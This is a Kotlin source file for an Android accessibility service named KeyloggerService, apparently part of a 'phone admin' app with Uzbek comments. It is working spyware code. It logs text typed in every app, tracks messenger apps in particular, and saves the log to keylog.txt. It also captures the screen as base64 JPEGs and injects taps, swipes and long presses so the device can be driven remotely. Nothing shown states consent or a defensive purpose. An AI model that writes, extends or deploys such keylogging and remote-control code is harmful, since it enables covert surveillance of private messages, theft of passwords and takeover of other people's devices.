package uz.phoneadmin.app

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityService.ScreenshotResult
import android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
import android.accessibilityservice.AccessibilityServiceInfo
import android.accessibilityservice.GestureDescription
import android.graphics.Bitmap
import android.graphics.Path
import android.hardware.HardwareBuffer
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.util.Base64
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import androidx.core.content.ContextCompat
import java.io.ByteArrayOutputStream
import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.CopyOnWriteArrayList

class KeyloggerService : AccessibilityService() {

    private val mainHandler = Handler(Looper.getMainLooper())

    companion object {
        @Volatile var instance: KeyloggerService? = null
            private set

        private val logs = CopyOnWriteArrayList<String>()
        private const val MAX_LOGS = 1000
        @Volatile private var lastText: String = ""

        fun isEnabled(): Boolean = instance != null
        fun getLogs(): List<String> = logs.toList()
        fun clearLogs() { logs.clear(); lastText = "" }

        fun addLog(entry: String) {
            val ts = SimpleDateFormat("HH:mm:ss", Locale.getDefault()).format(Date())
            logs.add("[$ts] $entry")
            if (logs.size > MAX_LOGS) logs.removeAt(0)
        }

        fun dumpToFile(ctx: android.content.Context): File {
            val f = File(ctx.filesDir, "keylog.txt")
            f.writeText(logs.joinToString("\n"))
            return f
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        MessengerController.attach(this)
        serviceInfo = serviceInfo.apply {
            eventTypes = AccessibilityEvent.TYPES_ALL_MASK
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            flags = flags or AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS
            notificationTimeout = 100
        }
        addLog("KEYLOGGER: xizmat ulandi")
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event ?: return
        when (event.eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val text = event.text?.joinToString("") ?: return
                if (text.isEmpty() || text == lastText) return
                lastText = text
                val pkg = event.packageName?.toString() ?: "?"
                val cls = event.className?.toString()?.substringAfterLast('.') ?: "?"
                addLog("TEXT [$pkg/$cls]: $text")
                if (pkg in MessengerController.SUPPORTED_PACKAGES) {
                    addLog("MSGR [$pkg]: $text")
                }
            }
            AccessibilityEvent.TYPE_VIEW_FOCUSED -> {
                val pkg = event.packageName?.toString() ?: "?"
                val cls = event.className?.toString()?.substringAfterLast('.') ?: "?"
                addLog("FOCUS [$pkg/$cls]")
            }
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                val pkg = event.packageName?.toString() ?: "?"
                val cls = event.className?.toString()?.substringAfterLast('.') ?: "?"
                if (pkg in MessengerController.SUPPORTED_PACKAGES) {
                    addLog("MSGR_WINDOW [$pkg/$cls]")
                }
            }
        }
    }

    override fun onInterrupt() { addLog("KEYLOGGER: uzildi") }

    override fun onDestroy() {
        MessengerController.detach()
        instance = null
        super.onDestroy()
    }

    fun takeScreenshotBase64(callback: (String?) -> Unit) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) {
            callback(null)
            return
        }
        try {
            takeScreenshot(
                Display.DEFAULT_DISPLAY,
                ContextCompat.getMainExecutor(this),
                object : TakeScreenshotCallback {
                    override fun onSuccess(screenshot: ScreenshotResult) {
                        var hw: HardwareBuffer? = null
                        try {
                            hw = screenshot.hardwareBuffer
                            val hwBmp = Bitmap.wrapHardwareBuffer(hw, screenshot.colorSpace)
                            if (hwBmp == null) { callback(null); return }
                            val soft = hwBmp.copy(Bitmap.Config.ARGB_8888, false)
                            hwBmp.recycle()
                            if (soft == null) { callback(null); return }
                            val out = ByteArrayOutputStream()
                            soft.compress(Bitmap.CompressFormat.JPEG, 85, out)
                            soft.recycle()
                            callback(Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP))
                        } catch (e: Exception) {
                            LogStore.add("SCR", "screenshot: ${e.message}")
                            callback(null)
                        } finally {
                            try { hw?.close() } catch (_: Exception) {}
                        }
                    }
                    override fun onFailure(errorCode: Int) {
                        LogStore.add("SCR", "screenshot failed: $errorCode")
                        callback(null)
                    }
                }
            )
        } catch (e: Exception) {
            LogStore.add("SCR", "takeScreenshot: ${e.message}")
            callback(null)
        }
    }

    // --- YANGI: gesture boshqaruv funksiyalari (main oqimda) ---

    fun performTap(x: Float, y: Float, duration: Long = 80): Boolean {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return false
        return try {
            val path = Path().apply { moveTo(x, y) }
            val g = GestureDescription.Builder()
                .addStroke(GestureDescription.StrokeDescription(path, 0, duration))
                .build()
            mainHandler.post { dispatchGesture(g, null, null) }
            true
        } catch (_: Exception) { false }
    }

    fun performSwipe(x1: Float, y1: Float, x2: Float, y2: Float, duration: Long = 300): Boolean {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return false
        return try {
            val path = Path().apply {
                moveTo(x1, y1)
                lineTo(x2, y2)
            }
            val g = GestureDescription.Builder()
                .addStroke(GestureDescription.StrokeDescription(path, 0, duration))
                .build()
            mainHandler.post { dispatchGesture(g, null, null) }
            true
        } catch (_: Exception) { false }
    }

    fun performLongPress(x: Float, y: Float, duration: Long = 650): Boolean =
        performTap(x, y, duration)
}
